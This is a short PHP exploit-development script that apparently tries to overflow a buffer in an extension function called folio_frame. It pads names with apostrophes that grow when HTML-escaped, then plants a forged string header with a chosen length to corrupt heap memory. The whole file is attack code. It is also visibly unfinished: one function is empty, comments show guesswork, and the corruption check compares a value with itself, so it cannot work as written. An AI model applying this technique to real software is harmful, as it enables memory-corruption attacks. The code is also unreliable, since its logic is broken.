<?php
// Usage: php -d extension=... nonce_corrupt_cli.php A C target padmode
function make_payload($A, $C, $target, $suffix_bytes) {
    // Build name of original length A. Escaped output: q apostrophes -> q*6 bytes, then suffix, then fill safe 'A's.
    // Want suffix start at output offset C (or given position). Solve q*6 + pre = C.
}
function esc($s) { return strtr($s, ['&'=>'&amp;','"'=>'&quot;',"'"=>'&#039;','<'=>'&lt;','>'=>'&gt;']); }
function run_case($A, $C, $target, $q, $pre_len, $suffix) {
    $pre = str_repeat("'", $q) . str_repeat("B", $pre_len);
    $name = $pre . $suffix;
    if (strlen($name) > $A) return null;
    $name .= str_repeat("C", $A - strlen($name));
    $memo = str_repeat("M", $C - 24); // want allocation total C? approximate len C-24?
    $reserve = str_repeat("R", 255);
    $nonce = "0123456789abcdef0123456789abcdef";
    $before = $nonce;
    $frame = @folio_frame($name, $memo, $reserve);
    $after = $nonce;
    return [$before, $after, strlen($frame['memo'] ?? ''), substr($frame['memo'] ?? '',0,16), strlen($name), strlen(esc($name))];
}
$A = intval($argv[1] ?? 64); $C=intval($argv[2] ?? 64); $target=intval($argv[3] ?? 0x1000);
// fixed header suffix for valid memo len: refcount/type/hash/len
$hdr = pack('V',1).pack('V',0x16).pack('P',0).pack('P',$target);
for ($q=0;$q<min($A,80);$q++) {
  $outq=$q*6;
  for ($pre=0;$pre<8;$pre++) {
    $res=run_case($A,$C,$target,$q,$pre,$hdr);
    if (!$res) continue;
    [$before,$after,$mlen,$mstart,$nlen,$elen]=$res;
    if ($after!==$before) {
      echo "CORR A=$A C=$C q=$q pre=$pre n=$after mlen=$mlen elen=$elen\n";
      exit;
    }
  }
}
echo "no change\n";
?>
